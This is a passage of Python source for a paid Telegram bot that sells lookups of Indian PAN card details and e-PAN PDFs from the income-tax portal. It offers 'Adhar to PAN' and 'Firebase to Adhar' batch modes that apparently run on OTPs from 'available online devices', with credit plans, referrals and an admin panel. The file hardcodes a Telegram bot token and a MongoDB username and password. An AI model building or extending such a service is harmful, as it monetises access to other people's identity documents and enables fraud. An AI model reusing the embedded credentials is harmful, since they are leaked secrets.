import asyncio
import base64
import html
import json
import logging
import os
import random
import re
import string
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timedelta, timezone
from io import BytesIO

import aiohttp
import requests
from curl_cffi import requests as curl_requests
from pymongo import MongoClient
from selenium import webdriver
from selenium.common.exceptions import NoSuchElementException
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys

# ============== INDIA TIMEZONE & LOGGING SETUP ==============
os.environ["TZ"] = "Asia/Kolkata"
if hasattr(time, "tzset"):
    time.tzset()

INDIA_TZ = timezone(timedelta(hours=5, minutes=30))
INDIA_LOCATION = "India (IST, UTC+05:30)"

def now_ist() -> datetime:
    return datetime.now(INDIA_TZ)

class ISTFormatter(logging.Formatter):
    def formatTime(self, record, datefmt=None):
        dt = datetime.fromtimestamp(record.created, tz=INDIA_TZ)
        if datefmt:
            return dt.strftime(datefmt)
        return dt.strftime("%Y-%m-%d %H:%M:%S IST")

handler = logging.StreamHandler(sys.stdout)
handler.setFormatter(ISTFormatter("[%(asctime)s] %(levelname)s - %(message)s"))
logger = logging.getLogger("ModxPanBot")
logger.setLevel(logging.INFO)
logger.handlers = [handler]
logger.propagate = False

os.environ["TF_CPP_MIN_LOG_LEVEL"] = "3"
os.environ["WDM_LOG"] = "0"

# ============== CONFIG & CONSTANTS ==============
DIVIDER = "━━━━━━━━━━━━━━━"
BOT_NAME = "✜ MrPbail"
MAX_BATCH_DEVICES = 10
OTP_TIMEOUT = 30
OTP_POLL_INTERVAL = 2

TELEGRAM_BOT_TOKEN = os.environ.get("BOT_TOKEN", "8435931262:AAEfPkTtYmdWw5Sdv1FYovSsbt4oI-yJE3Y").strip()
OWNER_IDS = {8337013809, 2046201487}
OWNER_USERNAME = "@Myfriendyy"
SESSION_TIMEOUT = 180
MAINTENANCE_MODE = False
LOG_CHANNEL_ID = -1003912638734
CHANNEL_USERNAME = "@TeamSecretEmpire"
CHANNEL_LINK = "https://t.me/TeamSecretEmpire"
MUST_JOIN_CHANNEL = True

EPAN_HOME_URL = "https://eportal.incometax.gov.in/iec/foservices/"
EPAN_GET_ENTITY_URL = "https://eportal.incometax.gov.in/iec/servicesapi/getEntity"
EPAN_VALIDATE_OTP_URL = "https://eportal.incometax.gov.in/iec/servicesapi/validateOTP"
EPAN_ENC_BASE_URL = "https://eportal.incometax.gov.in/iec/document/enc"
EPAN_PDF_URL = "https://eportal.incometax.gov.in/iec/document/epan"

LIMITED_PLANS = {
    'l1':    {'name': '1 Search',     'price': '$0.25'},
    'l5':    {'name': '5 Searches',    'price': '$1.00'},
    'l10':   {'name': '10 Searches',   'price': '$1.80'},
    'l20':   {'name': '20 Searches',   'price': '$3.00'},
    'l30':   {'name': '30 Searches',   'price': '$4.00'},
    'l50':   {'name': '50 Searches',   'price': '$6.00'},
    'l100':  {'name': '100 Searches',  'price': '$10.00'},
    'l200':  {'name': '200 Searches',  'price': '$18.00'},
    'l500':  {'name': '500 Searches',  'price': '$35.00'},
    'l1000': {'name': '1000 Searches', 'price': '$60.00'},
}

UNLIMITED_PLANS = {
    'u1d':   {'name': '1 Day Unlimited',    'price': '$1.50'},
    'u3d':   {'name': '3 Days Unlimited',   'price': '$3.00'},
    'u7d':   {'name': '7 Days Unlimited',   'price': '$6.00'},
    'u15d':  {'name': '15 Days Unlimited',  'price': '$10.00'},
    'u1m':   {'name': '1 Month Unlimited',  'price': '$18.00'},
    'u3m':   {'name': '3 Months Unlimited', 'price': '$35.00'},
    'u6m':   {'name': '6 Months Unlimited', 'price': '$50.00'},
    'u12m':  {'name': '1 Year Unlimited',   'price': '$75.00'},
    'ulife': {'name': 'Lifetime Unlimited', 'price': '$99.00'},
}

USER_AGENTS = [
    {
        'label': 'Chrome 124 / Windows 11 (IN)',
        'ua': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
        'platform': 'Win32',
        'vendor': 'Google Inc.',
        'languages': ['en-IN', 'hi-IN', 'en']
    },
    {
        'label': 'Chrome 123 / Windows 10 (IN)',
        'ua': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36',
        'platform': 'Win32',
        'vendor': 'Google Inc.',
        'languages': ['en-IN', 'en']
    }
]

# ============== MONGO DB SRV DOH RESOLVER ==============
def _resolve_mongo_srv_via_doh(srv_uri: str) -> str:
    m = re.match(r'^mongodb\+srv://([^:@]+):([^@]+)@([^/?]+)(.*)?$', srv_uri)
    if not m:
        return srv_uri
    user, pwd, host, rest = m.group(1), m.group(2), m.group(3), m.group(4) or ''
    srv_query = f'_mongodb._tcp.{host}'
    try:
        resp = requests.get(f'https://dns.google/resolve?name={srv_query}&type=SRV', timeout=8)
        data = resp.json()
        answers = data.get('Answer', [])
        if not answers:
            return srv_uri
        hosts = []
        for ans in answers:
            parts = ans.get('data', '').split()
            if len(parts) == 4:
                port = parts[2]
                target = parts[3].rstrip('.')
                hosts.append(f'{target}:{port}')
        if not hosts:
            return srv_uri
        txt_resp = requests.get(f'https://dns.google/resolve?name={host}&type=TXT', timeout=8)
        txt_data = txt_resp.json()
        auth_source = 'admin'
        replicaset = None
        for txt_ans in txt_data.get('Answer', []):
            txt_val = txt_ans.get('data', '').strip('"')
            for part in txt_val.split('&'):
                if part.startswith('authSource='):
                    auth_source = part.split('=', 1)[1]
                elif part.startswith('replicaSet='):
                    replicaset = part.split('=', 1)[1]
        hosts_str = ','.join(hosts)
        qs_parts = [f'authSource={auth_source}', 'tls=true']
        if replicaset:
            qs_parts.append(f'replicaSet={replicaset}')
        return f'mongodb://{user}:{pwd}@{hosts_str}/?{"&".join(qs_parts)}'
    except Exception as e:
        logger.warning(f"DoH SRV resolution note: {e}")
        return srv_uri

# ============== MONGO DB SETUP ==============
MONGO_URI = os.environ.get("MONGO_URI", "mongodb+srv://mouktikchalia59109d_db_user:KaQ6Mi2WXCWcBg5O@cluster0.msffrmy.mongodb.net/?appName=Cluster0")
MONGO_URI = _resolve_mongo_srv_via_doh(MONGO_URI)

try:
    mongo_client = MongoClient(MONGO_URI, serverSelectionTimeoutMS=10000, connectTimeoutMS=10000, tls=True)
    db = mongo_client["modxpan_bot"]

    users_col = db["users"]
    keys_collection = db["redeem_keys"]
    settings_col = db["settings"]
    logs_col = db["activity_logs"]
    mongo_client.admin.command('ping')
    logger.info(f"Connected to MongoDB successfully! Location: {INDIA_LOCATION}")
except Exception as e:
    logger.warning(f"MongoDB connection failed ({e}) — running with local memory storage fallback.")
    class LocalCollection:
        def __init__(self): self.data = {}
        def find_one(self, query):
            q_id = query.get("_id")
            if q_id: return self.data.get(str(q_id))
            for k, v in self.data.items():
                if all(v.get(qk) == qv for qk, qv in query.items() if not qk.startswith('$')):
                    return v
            return None
        def insert_one(self, doc): self.data[str(doc["_id"])] = doc
        def update_one(self, query, update):
            doc = self.find_one(query)
            if doc:
                if "$set" in update: doc.update(update["$set"])
                if "$inc" in update:
                    for ik, iv in update["$inc"].items():
                        doc[ik] = doc.get(ik, 0) + iv
                if "$unset" in update:
                    for uk in update["$unset"]: doc.pop(uk, None)
        def find(self, query): return list(self.data.values())
        def count_documents(self, query): return len(self.find(query))

    users_col = LocalCollection()
    keys_collection = LocalCollection()
    settings_col = LocalCollection()
    logs_col = LocalCollection()

setting = settings_col.find_one({"_id": "config"})
if not setting:
    settings_col.insert_one({"_id": "config", "maintenance_mode": False, "must_join": True})
    MAINTENANCE_MODE = False
    MUST_JOIN_CHANNEL = True
else:
    MAINTENANCE_MODE = setting.get("maintenance_mode", False)
    MUST_JOIN_CHANNEL = setting.get("must_join", True)

# ============== IN-MEMORY USER CACHE & ASYNC LOGGING ==============
USER_CACHE = {}
CACHE_TTL = 15
cache_lock = threading.Lock()
log_executor = ThreadPoolExecutor(max_workers=4, thread_name_prefix="log_worker")

def get_cached_user(user_id_str):
    with cache_lock:
        if user_id_str in USER_CACHE:
            doc, ts = USER_CACHE[user_id_str]
            if time.time() - ts < CACHE_TTL:
                return doc
    return None

def set_cached_user(user_id_str, user_doc):
    with cache_lock:
        if user_doc:
            USER_CACHE[str(user_id_str)] = (user_doc, time.time())

def invalidate_cached_user(user_id_str):
    with cache_lock:
        USER_CACHE.pop(str(user_id_str), None)

def log_activity(chat_id, action, status, duration=0.0, error=None):
    def _async_log():
        try:
            logs_col.insert_one({
                "timestamp": now_ist(),
                "timezone": "Asia/Kolkata",
                "chat_id": str(chat_id),
                "action": action,
                "status": status,
                "duration": float(duration),
                "error": error
            })
        except Exception:
            pass
    log_executor.submit(_async_log)

def get_user_log_tag(user_id):
    try:
        uid = str(user_id)
        u = get_user(uid)
        if u:
            username = u.get('username')
            first_name = u.get('first_name')
            clean_f = re.sub(r'[^\x00-\x7F]+', '', first_name).strip() if first_name else ''
            clean_u = re.sub(r'[^\x00-\x7F]+', '', username).strip() if username else ''
            parts = []
            if clean_f and clean_f.lower() != "unknown": parts.append(clean_f)
            if clean_u: parts.append(f"@{clean_u}")
            if parts: return f"[{uid} {' '.join(parts)}]"
            return f"[{uid}]"
    except Exception:
        pass
    return f"[{user_id}]"

def ensure_user(user_id, referrer_id=None, first_name=None, last_name=None, username=None):
    uid = str(user_id)
    user = users_col.find_one({"_id": uid})
    if user is None:
        full_name = f"{first_name or ''} {last_name or ''}".strip() or "Unknown"
        new_user = {
            "_id": uid,
            "first_name": full_name,
            "username": username,
            "credits": 2,
            "lifetime": False,
            "referred_by": str(referrer_id) if referrer_id else None,
            "referral_count": 0,
            "searches": 0,
            "joined": now_ist().isoformat()
        }
        users_col.insert_one(new_user)
        if referrer_id:
            rid = str(referrer_id)
            if rid != uid:
                users_col.update_one(
                    {"_id": rid},
                    {"$inc": {"credits": 1, "referral_count": 1}}
                )
                try:
                    ref_user = get_user(rid)
                    new_ref_credits = ref_user.get('credits', 0)
                    cr_display = "Lifetime" if ref_user.get('lifetime') else f"{int(new_ref_credits)} Credits"
                    referral_uname_str = f" (@{username})" if username else ""

                    send_message(
                        int(rid),
                        f"🎁 <b>Referral Reward!</b>\n"
                        f"{DIVIDER}\n"
                        f"👤 <b>{full_name}</b>{referral_uname_str} has joined using your link!\n\n"
                        f"◆ <b>Reward:</b> <code>+1 Free Search</code>\n"
                        f"◆ <b>New Balance:</b> <code>{cr_display}</code>\n\n"
                        f"<i>Keep sharing your referral link to earn more free searches!</i>"
                    )
                except Exception as ex:
                    logger.debug(f"Referrer notification error: {ex}")

        try:
            uname_str = f"@{username}" if username else "N/A"
            msg = (
                f"🟢 <b>NEW USER ALERT</b>\n"
                f"{DIVIDER}\n"
                f"👤 <b>Name:</b> {full_name}\n"
                f"👨‍💻 <b>User:</b> {uname_str}\n"
                f"🆔 <b>ID:</b> <code>{uid}</code>"
            )
            if referrer_id:
                referrer = users_col.find_one({"_id": str(referrer_id)})
                ref_uname = f"@{referrer.get('username')}" if referrer and referrer.get('username') else "Unknown"
                msg += f"\n🔗 <b>Referred By:</b> {ref_uname} (<code>{referrer_id}</code>)"
            send_log(msg)
        except Exception:
            pass
        return True
    else:
        current_first = user.get('first_name')
        current_user = user.get('username')
        full_name = f"{first_name or ''} {last_name or ''}".strip() or None
        upd = {}
        if full_name and full_name != current_first: upd['first_name'] = full_name
        if username != current_user: upd['username'] = username
        if upd:
            users_col.update_one({"_id": uid}, {"$set": upd})
    return False

def get_user(user_id):
    uid = str(user_id)
    cached = get_cached_user(uid)
    if cached: return cached
    doc = users_col.find_one({"_id": uid})
    if doc: set_cached_user(uid, doc)
    return doc

def _parse_iso_ist(val: str):
    dt = datetime.fromisoformat(val)
    if dt.tzinfo is None:
        return dt.replace(tzinfo=INDIA_TZ)
    return dt.astimezone(INDIA_TZ)

def check_expiry(user):
    if user and user.get('expiry'):
        try:
            if _parse_iso_ist(user['expiry']) > now_ist():
                return True
        except Exception:
            pass
    return False

def check_and_notify_expiry(chat_id):
    u = get_user(chat_id)
    if not u: return
    expiry_str = u.get('expiry')
    if expiry_str and not u.get('lifetime'):
        try:
            expiry_dt = _parse_iso_ist(expiry_str)
            now = now_ist()
            if now < expiry_dt <= (now + timedelta(hours=1)) and not u.get('expiry_warning_notified'):
                users_col.update_one({"_id": str(chat_id)}, {"$set": {"expiry_warning_notified": True}})
                invalidate_cached_user(chat_id)
                send_message(chat_id, "⏳ <b>Unlimited Plan Expiring Soon!</b>\n\nYour Unlimited plan will expire in 1 hour. Tap /buy to extend your access!")
                send_log(f"🔔 <b>1-HOUR REMINDER SENT</b>\n👤 User ID: <code>{chat_id}</code>")

            if expiry_dt <= now and not u.get('expiry_notified'):
                users_col.update_one({"_id": str(chat_id)}, {"$set": {"expiry_notified": True}})
                invalidate_cached_user(chat_id)
                balance = int(u.get('credits', 0))
                send_message(chat_id, f"⏰ <b>Plan Expired</b>\n\nYour Unlimited plan has ended.\n◈ <b>Restored Balance:</b> <code>{balance}</code> Searches\n\n<i>Tap /buy to top-up again! 🚀</i>")
                send_log(f"⏰ <b>UNLIMITED PLAN EXPIRED</b>\n👤 User: <code>{chat_id}</code>")
        except Exception:
            pass

def get_credits(user_id):
    u = get_user(user_id)
    if u is None: return 0
    if u.get('lifetime') or check_expiry(u): return float('inf')
    return u.get('credits', 0)

def has_credits(user_id):
    return get_credits(user_id) > 0

def add_credits(user_id, amount, make_lifetime=False):
    uid = str(user_id)
    user = get_user(user_id)
    if user is None:
        ensure_user(user_id)
    if make_lifetime:
        users_col.update_one({"_id": uid}, {"$set": {"lifetime": True, "is_premium": True}})
    else:
        users_col.update_one({"_id": uid}, {"$inc": {"credits": amount}, "$set": {"is_premium": True}})
    invalidate_cached_user(uid)

def deduct_credit(user_id):
    uid = str(user_id)
    user = get_user(user_id)
    if user:
        upd = {"$inc": {"searches": 1}}
        if not user.get('lifetime') and not check_expiry(user):
            new_credits = max(0, user.get('credits', 0) - 1)
            upd["$set"] = {"credits": new_credits}
        users_col.update_one({"_id": uid}, upd)
        invalidate_cached_user(uid)

# ============== SESSION MANAGEMENT ==============
user_sessions = {}
_sessions_lock = threading.Lock()

def get_session(chat_id):
    with _sessions_lock:
        return user_sessions.get(chat_id, {'step': 'main', 'data': {}, 'last_activity': time.time()})

def set_session(chat_id, step, data=None):
    with _sessions_lock:
        existing = user_sessions.get(chat_id, {})
        d = data if data is not None else existing.get('data', {})
        user_sessions[chat_id] = {'step': step, 'data': d, 'last_activity': time.time()}

def update_session_data(chat_id, key, value):
    with _sessions_lock:
        if chat_id not in user_sessions:
            user_sessions[chat_id] = {'step': 'main', 'data': {}, 'last_activity': time.time()}
        user_sessions[chat_id]['data'][key] = value
        user_sessions[chat_id]['last_activity'] = time.time()

def clear_session(chat_id):
    with _sessions_lock:
        user_sessions[chat_id] = {'step': 'main', 'data': {}, 'last_activity': time.time()}

# ============== TELEGRAM HTTP HELPERS ==============
_telegram_session = requests.Session()

def send_message(chat_id, text, reply_markup=None, disable_web_page_preview=True):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    data = {'chat_id': chat_id, 'text': text, 'parse_mode': 'HTML', 'disable_web_page_preview': disable_web_page_preview}
    if reply_markup: data['reply_markup'] = json.dumps(reply_markup) if isinstance(reply_markup, dict) else reply_markup
    try:
        return _telegram_session.post(url, json=data, timeout=10).json()
    except Exception as e:
        logger.error(f"send_message error: {e}")
        return None

def send_photo(chat_id, photo, caption="", reply_markup=None):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendPhoto"
    data = {'chat_id': chat_id, 'parse_mode': 'HTML'}
    if caption: data['caption'] = caption
    if reply_markup: data['reply_markup'] = json.dumps(reply_markup) if isinstance(reply_markup, dict) else reply_markup
    try:
        if isinstance(photo, bytes):
            files = {'photo': ('image.png', photo, 'image/png')}
            return _telegram_session.post(url, data=data, files=files, timeout=20).json()
        else:
            data['photo'] = photo
            return _telegram_session.post(url, data=data, timeout=20).json()
    except Exception as e:
        logger.error(f"send_photo error: {e}")
        return None

def send_document(chat_id, pdf_bytes: bytes, filename: str = "epan_card.pdf", caption: str = ""):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendDocument"
    data = {'chat_id': chat_id, 'parse_mode': 'HTML'}
    if caption:
        data['caption'] = caption
    files = {'document': (filename, BytesIO(pdf_bytes), 'application/pdf')}
    try:
        return _telegram_session.post(url, data=data, files=files, timeout=30).json()
    except Exception as e:
        logger.error(f"send_document error: {e}")
        return None

def safe_edit_message(chat_id, message_id, text, reply_markup=None, disable_web_page_preview=True):
    if not message_id:
        return send_message(chat_id, text, reply_markup, disable_web_page_preview)
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/editMessageText"
    data = {
        'chat_id': chat_id,
        'message_id': message_id,
        'text': text,
        'parse_mode': 'HTML',
        'disable_web_page_preview': disable_web_page_preview
    }
    if reply_markup:
        data['reply_markup'] = json.dumps(reply_markup) if isinstance(reply_markup, dict) else reply_markup
    try:
        return _telegram_session.post(url, json=data, timeout=10).json()
    except Exception as e:
        logger.debug(f"safe_edit_message error: {e}")
        return None

def edit_message(chat_id, message_id, text, reply_markup=None, disable_web_page_preview=True):
    if not message_id: return send_message(chat_id, text, reply_markup, disable_web_page_preview)
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/editMessageText"
    data = {'chat_id': chat_id, 'message_id': message_id, 'text': text, 'parse_mode': 'HTML', 'disable_web_page_preview': disable_web_page_preview}
    if reply_markup: data['reply_markup'] = json.dumps(reply_markup) if isinstance(reply_markup, dict) else reply_markup
    try:
        res = _telegram_session.post(url, json=data, timeout=10).json()
        if not res.get('ok'):
            return send_message(chat_id, text, reply_markup, disable_web_page_preview)
        return res
    except Exception as e:
        logger.error(f"edit_message error: {e}")
        return None

def copy_message(chat_id, from_chat_id, message_id):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/copyMessage"
    data = {'chat_id': chat_id, 'from_chat_id': from_chat_id, 'message_id': message_id}
    try:
        return _telegram_session.post(url, json=data, timeout=10).json()
    except Exception:
        return None

def send_log(text):
    if LOG_CHANNEL_ID:
        send_message(LOG_CHANNEL_ID, text)

# ============== CHANNEL MEMBERSHIP GATE ==============
def is_channel_member(user_id):
    try:
        r = _telegram_session.get(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/getChatMember",
            params={'chat_id': CHANNEL_USERNAME, 'user_id': user_id},
            timeout=6
        ).json()
        if r.get('ok'):
            return r['result']['status'] in ('member', 'administrator', 'creator')
    except Exception as e:
        logger.error(f"Channel membership check error: {e}")
    return False

def get_join_keyboard():
    return {
        'inline_keyboard': [
            [{'text': '📢 Join Channel', 'url': CHANNEL_LINK}],
            [{'text': '🔄 Verified / Try Again', 'callback_data': 'check_join'}]
        ]
    }

def channel_gate(chat_id):
    if chat_id in OWNER_IDS: return True
    if not is_channel_member(chat_id):
        send_message(
            chat_id,
            f"<b>{BOT_NAME}</b>\n{DIVIDER}\n"
            f"⚠️ <b>Must Join Channel</b>\n\n"
            f"You must join our updates channel to use this bot.\n\n"
            f"📢 Channel: {CHANNEL_USERNAME}",
            reply_markup=get_join_keyboard()
        )
        return False
    return True

def credit_gate(chat_id):
    if has_credits(chat_id): return True
    kb = {'inline_keyboard': [[{'text': '🛒 Buy Credits', 'callback_data': 'buy_menu'}]]}
    send_message(
        chat_id,
        f"<b>{BOT_NAME}</b>\n{DIVIDER}\n"
        f"❌ <b>Insufficient Balance</b>\n\n"
        f"You have <code>0</code> credits remaining.\n"
        f"Refer friends via /referral or purchase credits to continue.",
        reply_markup=kb
    )
    return False

# ============== KEYBOARDS ==============
def get_main_keyboard(user_id=None):
    kb = [
        ['◆  Get Pan Card', '◇  Adhar to Pan'],
        ['◇  Credits', '◇  Buy Credits'],
        ['◇  Referral', '◇  About Bot']
    ]
    return {'keyboard': [[{'text': b} for b in row] for row in kb], 'resize_keyboard': True}

def get_adhar_to_pan_menu_keyboard():
    return {
        'inline_keyboard': [
            [{'text': '📄 Adhar to PAN Pdf', 'callback_data': 'adhar_to_pan_pdf'}],
            [{'text': '🔥 Firebase to Adhar', 'callback_data': 'fb_to_adhar'}],
            [{'text': '💳 Firebase to PAN Details', 'callback_data': 'fb_to_pan_details'}],
            [{'text': '📄 Firebase to PAN PDFs', 'callback_data': 'fb_to_pan_pdfs'}],
            [{'text': '📦 Firebase to Adhar & PAN PDFs', 'callback_data': 'fb_to_adhar_pan_pdfs'}],
            [{'text': '✗  Cancel', 'callback_data': 'cancel_action'}]
        ]
    }

def get_cancel_keyboard():
    return {'inline_keyboard': [[{'text': '✗  Cancel', 'callback_data': 'cancel_action'}]]}

# ============== UI MENUS & FORMATTING ==============
def show_start_menu(chat_id, first_name):
    u = get_user(chat_id)
    cr_str = "♾️ Unlimited" if (u.get('lifetime') or check_expiry(u)) else f"{int(u.get('credits', 0))} Credits"
    ist_clock = now_ist().strftime("%d-%b-%Y %I:%M %p IST")
    text = (
        f"<b>{BOT_NAME}</b>\n\n"
        f"👋 Welcome, <b>{first_name}</b>!\n"
        f"🇮🇳 <b>Region:</b> <code>{INDIA_LOCATION}</code>\n"
        f"🕒 <b>IST Time:</b> <code>{ist_clock}</code>\n\n"
        f"💰 <b>Your Balance:</b> <code>{cr_str}</code>\n"
        f"{DIVIDER}\n"
        f"<i>Choose an action to proceed:</i>"
    )
    send_message(chat_id, text, reply_markup=get_main_keyboard(chat_id))

def show_credits_info(chat_id, message_id=None):
    u = get_user(chat_id)
    searches = u.get('searches', 0)
    cr_str = "♾️ Lifetime Unlimited" if u.get('lifetime') else ("♾️ Unlimited" if check_expiry(u) else f"{int(u.get('credits', 0))} Credits")
    text = (
        f"<b>{BOT_NAME}</b>\n{DIVIDER}\n"
        f"<b>[ 👤 YOUR PROFILE & BALANCE ]</b>\n\n"
        f"◆ <b>User ID:</b> <code>{chat_id}</code>\n"
        f"◆ <b>Balance:</b> <code>{cr_str}</code>\n"
        f"◆ <b>Searches Done:</b> <code>{searches}</code>\n"
        f"◆ <b>Referrals:</b> <code>{u.get('referral_count', 0)}</code>\n\n"
        f"<i>Use /redeem &lt;KEY&gt; to add credits or activate plans.</i>"
    )
    owner_clean = OWNER_USERNAME.replace("@", "")
    kb = {
        'inline_keyboard': [
            [
                {'text': '💳 Buy Credits', 'callback_data': 'buy'},
                {'text': '💬 Support', 'url': f'https://t.me/{owner_clean}'}
            ]
        ]
    }
    if message_id:
        edit_message(chat_id, message_id, text, reply_markup=kb)
    else:
        send_message(chat_id, text, reply_markup=kb)

def track_buy_interest(chat_id, plan_info=None):
    try:
        today_str = now_ist().strftime("%Y-%m-%d")
        user_doc = users_col.find_one({"_id": str(chat_id)})
        if not user_doc:
            return

        click_date = user_doc.get("buy_click_date")
        clicks = user_doc.get("buy_clicks_count", 0)
        last_logged_date = user_doc.get("last_buy_log_date")

        if click_date != today_str:
            clicks = 1
            click_date = today_str
        else:
            clicks += 1

        users_col.update_one(
            {"_id": str(chat_id)},
            {"$set": {"buy_click_date": click_date, "buy_clicks_count": clicks}}
        )

        should_trigger = (clicks >= 2) and (last_logged_date != today_str)
        if should_trigger:
            users_col.update_one(
                {"_id": str(chat_id)},
                {"$set": {"last_buy_log_date": today_str}}
            )
            name = user_doc.get("first_name", "Unknown")
            username = user_doc.get("username")
            uname_str = f" (@{username})" if username else ""
            plan_str = f"<b>{plan_info['name']}</b> ({plan_info['price']})" if plan_info else "Browsing Payment Plans"

            send_log(
                f"🛒 <b>PURCHASE INTEREST ALERT</b>\n"
                f"━━━━━━━━━━━━━━━\n"
                f"◆ User   — <b>{name}</b>{uname_str}\n"
                f"◆ ID     — <code>{chat_id}</code>\n"
                f"◆ Plan   — {plan_str}\n"
                f"◆ Clicks — <b>{clicks} buy actions today (IST)</b>\n\n"
                f"<i>💡 User is actively checking out payment plans. Contact them to offer help!</i>"
            )
    except Exception as e:
        logger.debug(f"track_buy_interest error: {e}")

def show_buy_menu(chat_id, message_id=None):
    track_buy_interest(chat_id)
    kb = {
        'inline_keyboard': [
            [{'text': '🔢 Limited Search Plans', 'callback_data': 'buy_menu_limited'}],
            [{'text': '♾ Unlimited Plans', 'callback_data': 'buy_menu_unlimited'}],
            [{'text': '⬅️ Back to Profile', 'callback_data': 'credits'}]
        ]
    }
    if message_id:
        edit_message(
            chat_id, message_id,
            f"<b>{BOT_NAME}</b>\n{DIVIDER}\n"
            f"💳 <b>Choose your plan type:</b>\n\n"
            f"💡 <i>Need help? Contact admin:</i> {OWNER_USERNAME}",
            reply_markup=kb
        )
    else:
        send_message(
            chat_id,
            f"<b>{BOT_NAME}</b>\n{DIVIDER}\n"
            f"💳 <b>Choose your plan type:</b>\n\n"
            f"💡 <i>Need help? Contact admin:</i> {OWNER_USERNAME}",
            reply_markup=kb
        )

def show_referral_info(chat_id):
    u = get_user(chat_id)
    ref_count = u.get('referral_count', 0)
    ref_link = f"https://t.me/{get_bot_username()}?start=ref_{chat_id}"
    text = (
        f"<b>{BOT_NAME}</b>\n{DIVIDER}\n"
        f"<b>[ 🎁 REFERRAL SYSTEM ]</b>\n\n"
        f"Earn <b>+1 Free Credit</b> for every user who joins using your link!\n\n"
        f"👥 <b>Total Referrals:</b> <code>{ref_count}</code>\n"
        f"🔗 <b>Your Link:</b>\n<code>{ref_link}</code>\n\n"
        f"<i>Share your link and get free searches instantly!</i>"
    )
    send_message(chat_id, text, reply_markup=get_main_keyboard(chat_id))

def show_about_bot(chat_id):
    text = (
        f"<b>✦ {BOT_NAME} — ᴀʙᴏᴜᴛ & ᴜsᴇʀ ɢᴜɪᴅᴇ ✦</b>\n"
        f"{DIVIDER}\n\n"
        f"<blockquote><b>Welcome to {BOT_NAME}!</b>\n"
        f"🇮🇳 <b>Location / Timezone:</b> <code>{INDIA_LOCATION}</code>\n"
        f"Your platform for PAN profile verification & available-device batch lookups.</blockquote>\n\n"
        f"<b>❖ 𝐅𝐞𝐚𝐭𝐮𝐫𝐞𝐬 & 𝐒𝐞𝐚𝐫𝐜𝐡 𝐌𝐨𝐝𝐞𝐬</b>\n"
        f"◈ <b>PAN Search</b> — Find PAN profile details via mobile authentication.\n"
        f"◈ <b>Adhar to PAN & Firebase Batches</b> — Processes available online devices (up to <code>{MAX_BATCH_DEVICES}</code>/batch, <code>{OTP_TIMEOUT}s</code> OTP timeout).\n\n"
        f"<b>❖ 𝐒𝐮𝐩𝐩𝐨𝐫𝐭 & 𝐀𝐝𝐦𝐢𝐧</b>\n"
        f"<blockquote>👑 <b>Admin:</b> {OWNER_USERNAME}\n"
        f"📢 <b>Channel:</b> {CHANNEL_LINK}</blockquote>\n"
        f"{DIVIDER}"
    )
    kb = {
        'inline_keyboard': [
            [
                {'text': '💬 Contact Admin', 'url': f'https://t.me/{OWNER_USERNAME.lstrip("@")}'},
                {'text': '📢 Official Channel', 'url': CHANNEL_LINK}
            ]
        ]
    }
    send_message(chat_id, text, reply_markup=kb)

def get_bot_username():
    try:
        res = _telegram_session.get(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/getMe", timeout=5).json()
        if res.get('ok'): return res['result']['username']
    except Exception:
        pass
    return "ModxPanBot"

# ============== ADMIN PANEL UI ==============
def build_admin_panel_text():
    total_u = users_col.count_documents({})
    active_keys = keys_collection.count_documents({"used": False})
    mm_status = "ON 🟢" if MAINTENANCE_MODE else "OFF 🔴"
    text = (
        f"<b>{BOT_NAME}</b>\n{DIVIDER}\n"
        f"<b>[ ⚙️ ADMIN CONTROL PANEL ]</b>\n\n"
        f"◆ <b>Timezone:</b> <code>{INDIA_LOCATION}</code>\n"
        f"◆ <b>Total Registered Users:</b> <code>{total_u}</code>\n"
        f"◆ <b>Unused Keys:</b> <code>{active_keys}</code>\n"
        f"◆ <b>Maintenance Mode:</b> {mm_status}\n"
        f"{DIVIDER}"
    )
    kb = {
        'inline_keyboard': [
            [
                {'text': '👥 Active Users', 'callback_data': 'panel_users_0'},
                {'text': '🔍 Search User', 'callback_data': 'panel_search_user'}
            ],
            [
                {'text': '🎟 Generate Key', 'callback_data': 'panel_gen_key'},
                {'text': '🚫 Revoke User', 'callback_data': 'panel_revoke'}
            ],
            [
                {'text': '📣 Broadcast', 'callback_data': 'panel_broadcast'},
                {'text': f'🔧 Maint: {mm_status}', 'callback_data': 'panel_toggle_mm'}
            ]
        ]
    }
    return text, kb

PAGE_SIZE = 10

def format_plan_display(u, days_left=None):
    if u.get('lifetime'):
        return "Lifetime Unlimited"
    unlim_days = u.get('unlimited_days')
    if unlim_days:
        try:
            d = int(unlim_days)
            if d == 1: return "1 Day Unlimited"
            if d % 30 == 0:
                m = d // 30
                return f"{m} Month{'s' if m > 1 else ''} Unlimited"
            return f"{d} Days Unlimited"
        except Exception:
            pass
    if days_left is not None and days_left >= 0:
        d = days_left
        if d <= 1: return "1 Day Unlimited"
        if d % 30 == 0:
            m = d // 30
            return f"{m} Month{'s' if m > 1 else ''} Unlimited"
        return f"{d} Days Unlimited"
    cr = u.get('credits', 0)
    return f"{int(cr)} Credits" if cr > 0 else "Unlimited"

def show_user_profile_admin(chat_id, target_uid, message_id=None):
    user_doc = get_user(target_uid)
    if not user_doc:
        send_message(chat_id, f"❌ User {target_uid} not found.")
        return
    uid = str(user_doc.get('_id', target_uid))
    first_name = user_doc.get('first_name', 'Unknown')
    username = user_doc.get('username')
    username_display = f"@{username}" if username else "N/A"
    searches = user_doc.get('searches', 0)
    now = now_ist()
    expiry_str = user_doc.get('expiry')
    expiry_dt = None
    days_left = None
    if expiry_str and not user_doc.get('lifetime'):
        try:
